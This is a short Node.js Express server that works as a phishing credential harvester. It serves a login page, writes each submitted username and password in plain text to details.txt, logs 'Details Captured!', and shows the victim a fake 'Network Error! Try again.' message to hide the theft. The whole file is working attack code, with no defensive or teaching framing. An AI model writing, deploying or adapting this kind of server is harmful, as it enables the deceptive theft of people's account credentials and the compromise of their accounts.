const express = require('express');
const bodyParser = require('body-parser');
const fs = require('fs');
const app = express();

app.use(bodyParser.urlencoded({ extended: true }));

app.get('/', (req, res) => {
    res.sendFile(__dirname + '/index.html');
});

app.post('/login', (req, res) => {
    const data = `User: ${req.body.user} | Pass: ${req.body.pass}\n`;
    fs.appendFile('details.txt', data, (err) => {
        if (err) throw err;
        console.log("Details Captured!");
    });
    res.send("<h1>Network Error! Try again.</h1>");
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
